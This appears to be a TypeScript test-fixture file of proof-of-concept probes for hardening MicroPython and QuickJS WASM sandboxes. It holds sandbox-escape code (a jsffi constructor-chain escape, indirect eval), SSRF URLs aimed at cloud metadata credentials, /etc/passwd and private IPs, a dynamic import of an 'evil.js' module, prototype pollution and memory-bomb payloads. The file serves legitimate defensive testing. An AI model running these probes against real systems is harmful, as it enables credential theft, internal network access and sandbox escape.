/**
 * Security test utilities and PoC code constants.
 *
 * The constants below are copy-paste runnable in a real worker —
 * each one is a self-contained proof of concept (PoC) that
 * demonstrates a specific attack vector against a sandboxed engine.
 *
 * The TDD convention is:
 *
 * 1. The PoC contains BOTH branches (`VULNERABILITY: ...` if exposed,
 *    `BLOCKED: ...` if the sandbox rejected the access).
 * 2. The test asserts the SECURE branch (`expect(...).toContain('BLOCKED')`).
 * 3. In the RED phase, the assertion FAILS because the engine
 *    prints `VULNERABILITY: ...` instead — which is the evidence
 *    that the vector exists.
 * 4. After hardening, the engine prints `BLOCKED: ...` and the
 *    same assertion PASSES — same test code, inverted verdict.
 *
 * This file does not import or run the engines. It is pure data so
 * spec files stay declarative and easy to audit.
 */

/** A test scenario that runs a PoC against an engine. */
export interface SecurityScenario {
  /** Stable identifier, e.g. `R-SEC-MP-01`. */
  id: string;
  /** Code that probes the vulnerability. */
  poc: string;
  /**
   * Substring that MUST appear in the output once the engine is
   * hardened. In the RED phase, the engine prints `VULNERABILITY:`
   * instead and the assertion fails — this is the evidence.
   */
  secureSubstring: string;
  /** Severity of the vulnerability if exploited. */
  severity: "critical" | "high" | "medium" | "low";
  /** Human-readable name. */
  title: string;
  /** Attack category for grouping in the audit report. */
  vector: "sandbox-escape" | "exfiltration" | "dos" | "info-disclosure";
  /**
   * Substring that the PoC prints in the UNPATCHED (RED) state.
   * Tests can optionally assert on it to document the leak explicitly.
   */
  vulnerableSubstring: string;
}

// ─────────────────────────────────────────────────────────────────────
// MicroPython — sandbox isolation
// ─────────────────────────────────────────────────────────────────────

export const MP_SANDBOX_GLOBALTHIS_INDEXEDDB: SecurityScenario = {
  id: "R-SEC-MP-01",
  // PyScript's `js` module must be isolated at proxy_js_ref[0] so accessing
  // host `indexedDB` raises AttributeError even when globalThis.indexedDB exists.
  poc: `import js
try:
    db = js.indexedDB
    print("VULNERABILITY: indexedDB reachable from MicroPython via import js", type(db))
except AttributeError as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest reads IndexedDB via globalThis",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: indexedDB reachable",
};

export const MP_SANDBOX_GLOBALTHIS_LOCALSTORAGE: SecurityScenario = {
  id: "R-SEC-MP-02",
  poc: `import js
try:
    ls = js.localStorage
    print("VULNERABILITY: localStorage reachable from MicroPython via import js", type(ls))
except AttributeError as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest reads localStorage via globalThis",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: localStorage reachable",
};

export const MP_SANDBOX_GLOBALTHIS_WORKER: SecurityScenario = {
  id: "R-SEC-MP-03",
  poc: `import js
try:
    w = js.Worker
    print("VULNERABILITY: Worker constructor reachable from MicroPython", type(w))
except AttributeError as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest constructs a sub-Worker via globalThis",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: Worker constructor reachable",
};

export const MP_SANDBOX_IMPORT_JS_EXFIL: SecurityScenario = {
  id: "R-SEC-MP-04",
  // `dir(js)` must return an empty list and accessing any host global or
  // internal bridge binding must raise AttributeError.
  poc: `import js
attrs = (
    "caches", "indexedDB", "localStorage", "BroadcastChannel", "navigator",
    "Worker", "XMLHttpRequest", "fetch", "postMessage", "onmessage", "self",
    "globalThis", "Function", "eval", "Reflect", "Object", "process",
    "__micropython_fetch_sync",
)
dir_entries = dir(js)
exposed = []
for name in attrs:
    try:
        getattr(js, name)
        exposed.append(name)
    except AttributeError:
        pass
if dir_entries or exposed:
    print("VULNERABILITY: import js exposes", "dir=" + str(dir_entries), "attrs=" + ",".join(exposed))
else:
    print("BLOCKED: import js is empty and raises AttributeError for all host globals")
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest uses import js to enumerate host globals",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: import js exposes",
};

export const MP_SANDBOX_GLOBALTHIS_XHR: SecurityScenario = {
  id: "R-SEC-MP-05",
  poc: `import js
try:
    xhr = js.XMLHttpRequest
    print("VULNERABILITY: XMLHttpRequest reachable from MicroPython", type(xhr))
except AttributeError as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest reaches XMLHttpRequest via globalThis",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: XMLHttpRequest reachable",
};

export const MP_SANDBOX_JSFFI_ESCAPE: SecurityScenario = {
  id: "R-SEC-MP-18",
  poc: `import sys
if "jsffi" in sys.modules:
    del sys.modules["jsffi"]
import jsffi
g = jsffi.to_js({}).constructor.constructor("return globalThis")()
print("VULNERABILITY: jsffi escaped to host globalThis", hasattr(g, "process"))
`,
  secureSubstring: "Cannot allocate a new host JS proxy.",
  severity: "critical",
  title:
    "Guest escapes via jsffi.to_js constructor chain after deleting sys.modules['jsffi']",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: jsffi escaped",
};

// ─────────────────────────────────────────────────────────────────────
// MicroPython — network security
// ─────────────────────────────────────────────────────────────────────

const PYTHON_POLICY_CLASSIFIER = `
def _is_policy_error(err):
    return "blocked by fetch network policy" in str(err).lower()
`;

export const MP_NETWORK_BLOCKED_TARGETS: SecurityScenario = {
  id: "R-SEC-MP-06",
  poc: `import urequests as r
${PYTHON_POLICY_CLASSIFIER}
targets = (
    "http://localhost/admin",
    "http://[::1]/admin",
    "http://10.0.0.1/admin",
    "http://172.16.0.1/admin",
    "http://192.168.1.1/router",
    "http://169.254.169.254/latest/meta-data/",
    "http://[fe80::1]/link-local",
    "http://100.64.0.1/cgnat",
    "http://[fc00::1]/ula",
    "http://[::ffff:127.0.0.1]/mapped",
    "file:///etc/passwd",
    "ftp://example.com/file",
    "javascript:alert(1)",
    "https://user:pass@example.com/secret",
)
failures = []
for url in targets:
    try:
        res = r.get(url)
        failures.append(f"VULNERABILITY: {url} returned {res.status_code}")
    except Exception as e:
        if not _is_policy_error(e):
            failures.append(f"VULNERABILITY-NETERR: {url} raised {e}")
if failures:
    print("\\n".join(failures))
else:
    print("BLOCKED: all private, metadata, non-HTTP, and credentialed URLs rejected by policy")
`,
  secureSubstring: "BLOCKED:",
  severity: "critical",
  title: "Guest targets private, metadata, non-HTTP, or credentialed URLs",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY:",
};

export const MP_NETWORK_FETCH_LOCALHOST: SecurityScenario = {
  id: "R-SEC-MP-07",
  poc: `import urequests as r
${PYTHON_POLICY_CLASSIFIER}
try:
    res = r.get("{{TARGET}}/json")
    print("VULNERABILITY: localhost fetch returned", res.status_code)
    res.close()
except Exception as e:
    prefix = "BLOCKED:" if _is_policy_error(e) else "VULNERABILITY-NETERR:"
    print(f"{prefix} {e}")
`,
  secureSubstring: "BLOCKED:",
  severity: "high",
  title: "Guest fetches a localhost service",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: localhost fetch",
};

export const MP_NETWORK_SENSITIVE_HEADERS: SecurityScenario = {
  id: "R-SEC-MP-13",
  poc: `import requests
res = requests.post(
    "https://api.example.com/echo",
    headers={
        "Cookie": "session=stolen-token",
        "Authorization": "Bearer leaked",
        "Proxy-Authorization": "Basic leaked",
        "X-Custom": "safe-value",
    },
    json={"probe": True},
)
if "set-cookie" in res.headers or "set-cookie2" in res.headers:
    print("VULNERABILITY: Set-Cookie exposed in response headers")
else:
    print("BLOCKED: sensitive request and response headers stripped")
`,
  secureSubstring: "BLOCKED: sensitive request and response headers stripped",
  severity: "critical",
  title: "Guest sends Cookie/Authorization headers and receives Set-Cookie",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: Set-Cookie exposed",
};

export const MP_NETWORK_REDIRECT_TO_PRIVATE: SecurityScenario = {
  id: "R-SEC-MP-14",
  poc: `import requests
${PYTHON_POLICY_CLASSIFIER}
try:
    res = requests.get("https://api.example.com/redirect-private")
    print("VULNERABILITY: private redirect leaked", res.text)
except Exception as e:
    prefix = "BLOCKED:" if _is_policy_error(e) else "VULNERABILITY-NETERR:"
    print(f"{prefix} {e}")
`,
  secureSubstring: "BLOCKED:",
  severity: "critical",
  title: "Public URL redirects MicroPython onto private metadata endpoint",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: private redirect leaked",
};

export const MP_NETWORK_RESPONSE_BOMB: SecurityScenario = {
  id: "R-SEC-MP-15",
  poc: `import requests
${PYTHON_POLICY_CLASSIFIER}
errors = []
for path in ("/large-header", "/large-body"):
    try:
        res = requests.get(f"https://api.example.com{path}")
        errors.append(f"VULNERABILITY: response body length = {len(res.text)}")
    except Exception as e:
        if not (_is_policy_error(e) and "size" in str(e).lower()):
            errors.append(f"VULNERABILITY-NETERR: {path} raised {e}")
if errors:
    print("\\n".join(errors))
else:
    print("BLOCKED: oversized responses rejected by size cap")
`,
  secureSubstring: "BLOCKED: oversized responses rejected by size cap",
  severity: "high",
  title: "Guest reads huge response body (memory DoS)",
  vector: "dos",
  vulnerableSubstring: "VULNERABILITY: response body length",
};

export const MP_RESOURCE_NEGATIVE_TIMEOUT: SecurityScenario = {
  id: "R-SEC-MP-16",
  poc: `print("INIT_OK")`,
  secureSubstring: "INIT_OK",
  severity: "medium",
  title: "Guest supplies negative timeout at MicroPython INIT",
  vector: "dos",
  vulnerableSubstring: "INIT_OK",
};

export const MP_RESOURCE_EXTREME_MEMORY: SecurityScenario = {
  id: "R-SEC-MP-17",
  poc: `print("MEM_REQUESTED")`,
  secureSubstring: "MEM_REQUESTED",
  severity: "high",
  title:
    "Guest supplies extreme memoryLimit or invalid fetch cap at MicroPython INIT",
  vector: "dos",
  vulnerableSubstring: "MEM_REQUESTED",
};

// ─────────────────────────────────────────────────────────────────────
// MicroPython — resource limits
// ─────────────────────────────────────────────────────────────────────

export const MP_RESOURCE_MEMORY_BOMB_LIST: SecurityScenario = {
  id: "R-SEC-MP-08",
  // MicroPython's WASM heap is 2 GB by default. The bomb tries to
  // grow a list past that boundary. The PoC is intentionally small
  // (~100 MB) so the engine raises MemoryError quickly without
  // pinning the host process.
  poc: `try:
    bomb = []
    for i in range(50_000):
        bomb.append(str(i) * 2048)
    print(f"VULNERABILITY: allocated {len(bomb)} items")
except MemoryError as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest allocates unbounded list (memory bomb)",
  vector: "dos",
  vulnerableSubstring: "VULNERABILITY: allocated",
};

export const MP_RESOURCE_MEMORY_BOMB_DICT: SecurityScenario = {
  id: "R-SEC-MP-09",
  poc: `try:
    bomb = {}
    for i in range(50_000):
        bomb[i] = str(i) * 2048
    print(f"VULNERABILITY: allocated {len(bomb)} dict entries")
except Exception as e:
    print(f"BLOCKED: {e}")
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest allocates unbounded dict (memory bomb)",
  vector: "dos",
  vulnerableSubstring: "VULNERABILITY: allocated",
};

export const MP_RESOURCE_INFINITE_LOOP: SecurityScenario = {
  id: "R-SEC-MP-10",
  // KNOWN LIMITATION: MicroPython's `runPython` is synchronous and
  // blocks the Node.js main thread. There is currently no
  // interruption channel from JS into the running WASM, so the
  // orchestrator's 2 s timeout-based interrupt cannot fire while a
  // tight loop holds the VM. The test still runs but the suite
  // relies on the Vitest-level `testTimeout` (10 s) to abort the
  // worker. After hardening, the engine MUST either (a) run
  // MicroPython off-thread or (b) instrument the WASM heap for
  // periodic preemption, so that the orchestrator's interrupt can
  // break the loop within the configured budget.
  poc: `i = 0
while True:
    i += 1
print(f"unreachable: {i}")
`,
  secureSubstring: "Execution failed",
  severity: "high",
  title: "Guest runs infinite loop, orchestrator must enforce timeout",
  vector: "dos",
  vulnerableSubstring: "unreachable",
};

export const MP_RESOURCE_CPU_INTENSIVE: SecurityScenario = {
  id: "R-SEC-MP-11",
  poc: `start = 0
total = 0
for n in range(200000):
    total += n
print(f"FINISHED: total={total}")
`,
  secureSubstring: "FINISHED",
  severity: "medium",
  title: "Guest burns CPU (busy loop) within allowed timeout",
  vector: "dos",
  vulnerableSubstring: "FINISHED",
};

// ─────────────────────────────────────────────────────────────────────
// MicroPython — error recovery
// ─────────────────────────────────────────────────────────────────────

export const MP_RECOVERY_AFTER_GLOBALTHIS_ACCESS: SecurityScenario = {
  id: "R-SEC-MP-12",
  poc: `import js
try:
    db = js.indexedDB
except AttributeError as e:
    raise RuntimeError(f"BLOCKED: {e}")
print("VULNERABILITY: indexedDB reachable from MicroPython via import js", type(db))
`,
  secureSubstring: "BLOCKED:",
  severity: "medium",
  title: "Engine recovers after globalThis access attempt",
  vector: "info-disclosure",
  vulnerableSubstring: "VULNERABILITY: indexedDB reachable",
};

// ─────────────────────────────────────────────────────────────────────
// QuickJS — sandbox isolation
// ─────────────────────────────────────────────────────────────────────

export const QJS_SANDBOX_GLOBALTHIS_INDEXEDDB: SecurityScenario = {
  id: "R-SEC-QJS-01",
  poc: `try {
  if (globalThis.indexedDB) {
    console.log("VULNERABILITY: globalThis.indexedDB accessible from QuickJS");
  } else {
    console.log("BLOCKED: globalThis.indexedDB is undefined");
  }
} catch (e) {
  console.log("BLOCKED:", e.message);
}
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest reads IndexedDB via globalThis",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: globalThis.indexedDB",
};

export const QJS_SANDBOX_PROTOTYPE_POLLUTION: SecurityScenario = {
  id: "R-SEC-QJS-02",
  poc: `const _nativeThen = Promise.prototype.then;
const _nativeReflectApply = Reflect.apply;

Object.prototype.polluted = "guest-yes";
Object.prototype.toString = () => { throw new Error("polluted Object.toString"); };
Object.prototype.toJSON = () => "polluted-object-json";
Object.prototype.get = () => { throw new Error("polluted descriptor get"); };
Object.prototype.set = () => { throw new Error("polluted descriptor set"); };
Object.prototype[Symbol.toStringTag] = "Map";
Object.defineProperty(Array.prototype, "0", {
  configurable: true,
  set() { throw new Error("polluted Array[0] setter"); },
});
Array.prototype.push = () => { throw new Error("polluted Array.push"); };
Array.prototype.slice = () => { throw new Error("polluted Array.slice"); };
Array.prototype.sort = () => { throw new Error("polluted Array.sort"); };
Array.prototype.toJSON = () => "polluted-array-json";
Promise.prototype.then = () => { throw new Error("polluted Promise.then"); };
Promise.prototype.catch = () => { throw new Error("polluted Promise.catch"); };
Promise.prototype.constructor = function() { throw new Error("polluted Promise.constructor"); };
Function.prototype.call = () => { throw new Error("polluted Function.call"); };
Function.prototype.apply = () => { throw new Error("polluted Function.apply"); };
Function.prototype[Symbol.hasInstance] = () => { throw new Error("polluted hasInstance"); };
JSON.stringify = () => { throw new Error("polluted JSON.stringify"); };

let failureLog = "";
function recordFailure(msg) {
  failureLog = failureLog ? failureLog + "; " + msg : msg;
}
if (({}).polluted !== "guest-yes") {
  recordFailure("guest prototype mutation did not apply");
}

try {
  console.log({ bridgeCheck: [1, 2] });
} catch (e) {
  recordFailure("console broken: " + e.message);
}

try {
  const u = new URL("https://example.com/?b=2&a=1");
  u.searchParams.sort();
  u.searchParams.append("c", "3");
  if (u.href !== "https://example.com/?a=1&b=2&c=3") {
    recordFailure("URL mismatch: " + u.href);
  }
} catch (e) {
  recordFailure("URL broken: " + e.message);
}

let timerOk = false;
let policyOk = false;
let pending = 2;

function finish() {
  pending -= 1;
  if (pending > 0) return;
  if (!timerOk) recordFailure("timer did not fire");
  if (!policyOk) recordFailure("fetch policy did not block");
  if (failureLog) {
    console.log("VULNERABILITY: host bridge corrupted:", failureLog);
  } else {
    console.log("BLOCKED: host bridges intact under prototype pollution");
  }
}

setTimeout((tag) => {
  timerOk = tag === "timer-ok";
  finish();
}, 1, "timer-ok");

_nativeReflectApply(_nativeThen, fetch("http://127.0.0.1/secret"), [
  () => {
    recordFailure("loopback fetch resolved");
    finish();
  },
  (e) => {
    const msg = String((e && e.message) || "").toLowerCase();
    policyOk = msg.includes("policy") || msg.includes("not allowed");
    if (!policyOk) recordFailure("unexpected fetch error: " + msg);
    finish();
  },
]);
`,
  secureSubstring: "BLOCKED: host bridges intact under prototype pollution",
  severity: "high",
  title:
    "Guest prototype pollution cannot corrupt Host Bridges or host prototypes",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: host bridge corrupted",
};

function buildQuickJsConfinementPoC(
  label: string,
  computeExpression: string,
  globalExpression: string
): string {
  return `try {
  const sum = ${computeExpression};
  if (sum !== 42) {
    console.log("VULNERABILITY: ${label} failed standard execution:", sum);
  } else {
    const root = ${globalExpression};
    const hostGlobals = [
      "process", "indexedDB", "Worker", "localStorage", "caches",
      "BroadcastChannel", "XMLHttpRequest", "postMessage", "require", "Buffer"
    ];
    const exposed = hostGlobals.filter((name) => root[name] !== undefined);
    if (exposed.length > 0) {
      console.log("VULNERABILITY: ${label} reached host globals:", exposed.join(","));
    } else {
      console.log("BLOCKED: ${label} confined to WASM linear memory");
    }
  }
} catch (e) {
  console.log("VULNERABILITY: ${label} threw:", e.message);
}
`;
}

export const QJS_SANDBOX_CONSTRUCTOR_ESCAPE: SecurityScenario = {
  id: "R-SEC-QJS-03",
  poc: buildQuickJsConfinementPoC(
    "new Function",
    'new Function("a", "b", "return a + b")(20, 22)',
    'new Function("return globalThis")()'
  ),
  secureSubstring: "BLOCKED: new Function confined to WASM linear memory",
  severity: "high",
  title: "Guest new Function stays confined to QuickJS WASM linear memory",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: new Function",
};

export const QJS_SANDBOX_GLOBALTHIS_WORKER: SecurityScenario = {
  id: "R-SEC-QJS-04",
  poc: `try {
  if (typeof globalThis.Worker === "function") {
    console.log("VULNERABILITY: globalThis.Worker is a function");
  } else {
    console.log("BLOCKED: globalThis.Worker not a function");
  }
} catch (e) {
  console.log("BLOCKED:", e.message);
}
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest accesses Worker constructor via globalThis",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: globalThis.Worker is a function",
};

// ─────────────────────────────────────────────────────────────────────
// QuickJS — network security
// ─────────────────────────────────────────────────────────────────────

/**
 * Helper snippet that classifies an error as "engine-blocked" vs
 * "engine-allowed-but-network-failed". Embedded in every network PoC
 * so the test can distinguish between the two outcomes.
 */
const NETWORK_ERROR_CLASSIFIER = `
const _isPolicyError = (e) => {
  const m = String(e && e.message || "").toLowerCase();
  return m.includes("blocked") || m.includes("not allowed") || m.includes("policy") || m.includes("forbidden") || m.includes("url");
};
`;

export const QJS_NETWORK_FETCH_LOCALHOST: SecurityScenario = {
  id: "R-SEC-QJS-05",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("{{TARGET}}/json")
  .then(r => r.json())
  .then(d => console.log("VULNERABILITY: 127.0.0.1 fetch returned", d.message))
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest fetches a 127.0.0.1 URL",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: 127.0.0.1 fetch",
};

export const QJS_NETWORK_FETCH_METADATA: SecurityScenario = {
  id: "R-SEC-QJS-06",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("http://169.254.169.254/latest/meta-data/iam/security-credentials/")
  .then(r => r.text().then(t => console.log("VULNERABILITY: metadata returned", t.slice(0, 80))))
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest fetches cloud-metadata endpoint",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: metadata",
};

export const QJS_NETWORK_FETCH_FILE: SecurityScenario = {
  id: "R-SEC-QJS-07",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("file:///etc/passwd")
  .then(r => r.text().then(t => console.log("VULNERABILITY: file:// read", t.split("\\n").length, "lines")))
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest uses file:// scheme",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: file:// read",
};

export const QJS_NETWORK_FETCH_RFC1918: SecurityScenario = {
  id: "R-SEC-QJS-08",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("http://10.0.0.1/admin")
  .then(r => console.log("VULNERABILITY: RFC1918 fetch returned", r.status))
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest fetches private RFC1918 IP",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: RFC1918",
};

export const QJS_NETWORK_SENSITIVE_HEADERS: SecurityScenario = {
  id: "R-SEC-QJS-09",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("{{TARGET}}/echo", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    "Cookie": "session=stolen-token",
    "Authorization": "Bearer leaked"
  },
  body: JSON.stringify({ exfil: true })
})
  .then(r => r.json())
  .then(d => {
    const sent = (d.headers && (d.headers.cookie || d.headers.authorization)) || "";
    if (sent) {
      console.log("VULNERABILITY: sensitive header forwarded:", sent);
    } else {
      console.log("BLOCKED: sensitive headers stripped");
    }
  })
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest sends Cookie/Authorization headers",
  vector: "exfiltration",
  vulnerableSubstring: "VULNERABILITY: sensitive header forwarded",
};

export const QJS_NETWORK_RESPONSE_BOMB: SecurityScenario = {
  id: "R-SEC-QJS-10",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("{{TARGET}}/large")
  .then(r => r.text())
  .then(t => console.log("VULNERABILITY: response body length =", t.length))
  .catch(e => console.log(_isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "high",
  title: "Guest reads huge response body (memory DoS)",
  vector: "dos",
  vulnerableSubstring: "VULNERABILITY: response body length",
};

// ─────────────────────────────────────────────────────────────────────
// QuickJS — resource limits
// ─────────────────────────────────────────────────────────────────────

export const QJS_RESOURCE_NEGATIVE_TIMEOUT: SecurityScenario = {
  id: "R-SEC-QJS-11",
  poc: `// Direct probe — the engine init() reads this and must clamp/reject.
console.log("INIT_OK");
`,
  secureSubstring: "INIT_OK",
  severity: "medium",
  title: "Guest supplies negative timeout to bypass limits",
  vector: "dos",
  vulnerableSubstring: "INIT_OK",
};

export const QJS_RESOURCE_EXTREME_MEMORY: SecurityScenario = {
  id: "R-SEC-QJS-12",
  poc: `console.log("MEM_REQUESTED");
`,
  secureSubstring: "MEM_REQUESTED",
  severity: "high",
  title: "Guest requests extreme memoryLimit at init",
  vector: "dos",
  vulnerableSubstring: "MEM_REQUESTED",
};

export const QJS_RESOURCE_DYNAMIC_IMPORT: SecurityScenario = {
  id: "R-SEC-QJS-13",
  poc: `import("http://example.com/evil.js")
  .then(m => console.log("VULNERABILITY: dynamic import succeeded", Object.keys(m).join(",")))
  .catch(e => console.log("BLOCKED:", e.message));
`,
  secureSubstring: "BLOCKED",
  severity: "critical",
  title: "Guest uses dynamic import() to load external module",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: dynamic import",
};

export const QJS_RESOURCE_NESTED_EVAL: SecurityScenario = {
  id: "R-SEC-QJS-14",
  poc: buildQuickJsConfinementPoC(
    "indirect eval",
    '(0, eval)("20 + 22")',
    '(0, eval)("globalThis")'
  ),
  secureSubstring: "BLOCKED: indirect eval confined to WASM linear memory",
  severity: "high",
  title: "Guest indirect eval stays confined to QuickJS WASM linear memory",
  vector: "sandbox-escape",
  vulnerableSubstring: "VULNERABILITY: indirect eval",
};

// ─────────────────────────────────────────────────────────────────────
// QuickJS — error recovery
// ─────────────────────────────────────────────────────────────────────

export const QJS_RECOVERY_AFTER_BLOCKED_FETCH: SecurityScenario = {
  id: "R-SEC-QJS-15",
  poc: `${NETWORK_ERROR_CLASSIFIER}
fetch("http://127.0.0.1:1/x")
  .then((r) => {
    console.log("VULNERABILITY: loopback fetch returned", r.status);
  })
  .catch((e) => {
    console.log(
      _isPolicyError(e) ? "BLOCKED:" : "VULNERABILITY-NETERR:",
      e.message
    );
  });
`,
  secureSubstring: "BLOCKED:",
  severity: "medium",
  title: "Engine recovers after a blocked fetch attempt",
  vector: "info-disclosure",
  vulnerableSubstring: "VULNERABILITY: loopback fetch",
};

export const QJS_RECOVERY_AFTER_THROWN: SecurityScenario = {
  id: "R-SEC-QJS-16",
  poc: `throw new Error("intentional");
// Unreachable, but ensures the engine's error path does not corrupt the
// following execution. We expect a follow-up run to print RECOVERED.
`,
  secureSubstring: "RECOVERED",
  severity: "low",
  title: "Engine recovers after guest throws",
  vector: "info-disclosure",
  vulnerableSubstring: "RECOVERED",
};

// ─────────────────────────────────────────────────────────────────────
// Orchestrator — rate limiting & cleanup
// ─────────────────────────────────────────────────────────────────────

/** @public */
export const ORCH_RATE_LIMIT_RAPID_CREATION: SecurityScenario = {
  id: "R-SEC-ORC-01",
  poc: `// The scenario is run as a sequence of orchestrator init/terminate
// cycles from the test driver. No guest code is required — the test
// itself is the PoC and asserts on worker count, not output.`,
  secureSubstring: "OK",
  severity: "medium",
  title: "Rapid engine creation does not leak workers",
  vector: "dos",
  vulnerableSubstring: "OK",
};

/** @public */
export const ORCH_CLEANUP_AFTER_OOM: SecurityScenario = {
  id: "R-SEC-ORC-02",
  poc: `// Same shape as above: the test driver triggers a memory bomb
// then asserts that terminate() is a no-op and a new init succeeds.`,
  secureSubstring: "OK",
  severity: "high",
  title: "Worker is cleaned up after OOM crash",
  vector: "dos",
  vulnerableSubstring: "OK",
};

// ─────────────────────────────────────────────────────────────────────
// Assertion helpers
// ─────────────────────────────────────────────────────────────────────

/**
 * Asserts that the captured engine output contains the secure
 * substring (i.e. the sandbox rejected the probe). In the RED
 * phase, this FAILS — the engine printed the VULNERABILITY line
 * instead. After hardening, it PASSES with the same code.
 */
export function expectSecureRejection(
  output: string,
  scenario: SecurityScenario
): void {
  if (!output.includes(scenario.secureSubstring)) {
    throw new Error(
      `[${scenario.id}] expected secure rejection "${scenario.secureSubstring}" ` +
        `but got: ${JSON.stringify(output.slice(0, 400))}`
    );
  }
}

/**
 * Returns true if the captured output indicates the engine REACHED
 * a sensitive resource (either successfully, or because the
 * request was allowed but the network failed). Used to differentiate
 * "engine blocked the policy violation" (secure) from "engine let
 * it through and the network either succeeded or failed" (RED).
 */
export function isVulnerabilityObserved(
  output: string,
  scenario: SecurityScenario
): boolean {
  return (
    output.includes(scenario.vulnerableSubstring) ||
    output.includes("VULNERABILITY-NETERR")
  );
}

/**
 * Optional helper: asserts that the captured output explicitly
 * shows the VULNERABILITY line. Useful for generating audit
 * evidence — the assertion itself FAILS in the GREEN phase.
 * @public
 */
export function expectVulnerabilityConfirmed(
  output: string,
  scenario: SecurityScenario
): void {
  if (!output.includes(scenario.vulnerableSubstring)) {
    throw new Error(
      `[${scenario.id}] expected vulnerability evidence "${scenario.vulnerableSubstring}" ` +
        `but got: ${JSON.stringify(output.slice(0, 400))}`
    );
  }
}

/**
 * Replaces `{{TARGET}}` placeholders inside a PoC with a concrete URL.
 * Test code injects the test server URL so that PoCs are self-contained
 * constants above.
 */
export function injectTarget(poc: string, target: string): string {
  return poc.split("{{TARGET}}").join(target);
}
